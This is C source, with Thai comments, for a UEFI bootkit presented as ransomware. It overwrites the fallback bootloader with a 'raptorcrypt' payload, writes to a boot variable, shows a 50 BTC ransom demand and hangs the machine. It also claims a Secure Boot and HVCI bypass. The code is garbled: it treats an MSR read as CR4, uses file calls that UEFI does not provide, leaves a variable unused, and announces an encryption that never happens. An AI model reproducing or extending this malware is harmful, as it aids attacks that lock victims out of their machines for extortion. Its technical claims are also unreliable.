// efi_bootkit.efi — รันก่อน Windows
#include <Uefi.h>

EFI_STATUS EFIAPI EfiMain(EFI_HANDLE ImageHandle, EFI_SYSTEM_TABLE *SystemTable) {
    // Bypass Secure Boot + HVCI (BlackLotus 2.patch)
    UINT64 cr4 = __readmsr(0xC0000084);
    __writemsr(0xC0000084, cr4 & ~(1ULL << 20)); // Disable SMAP

    // เขียนทับ bootx64.efi
    CHAR16 payload_path[] = L"\\EFI\\raptorcrypt\\bootx64.efi";
    UINT8 payload[16384];
    ReadFile(payload_path, payload, 16384);

    WriteFile(L"\\EFI\\BOOT\\bootx64.efi", payload, 16384);

    // แก้ BootOrder
    UINT8 bootorder[] = {0x00, 0x00};
    SystemTable->RuntimeServices->SetVariable(
        L"Boot0000",
        &gEfiGlobalVariableGuid,
        EFI_VARIABLE_BOOTSERVICE_ACCESS | EFI_VARIABLE_RUNTIME_ACCESS,
        sizeof(payload),
        payload
    );

    // แสดงข้อความ
    SystemTable->ConOut->SetAttribute(SystemTable->ConOut, EFI_RED | EFI_BACKGROUND_BLACK);
    SystemTable->ConOut->ClearScreen(SystemTable->ConOut);
    SystemTable->ConOut->OutputString(SystemTable->ConOut,
        L"\r\n\r\n   Your firmware has been encrypted by RaptorCrypt v5.0\r\n"
        L"   Pay 50 BTC to bc1qneuro2025...\r\n"
        L"   Or lose everything forever.\r\n\r\n");

    while (1) {} // Hang forever
    return EFI_SUCCESS;
}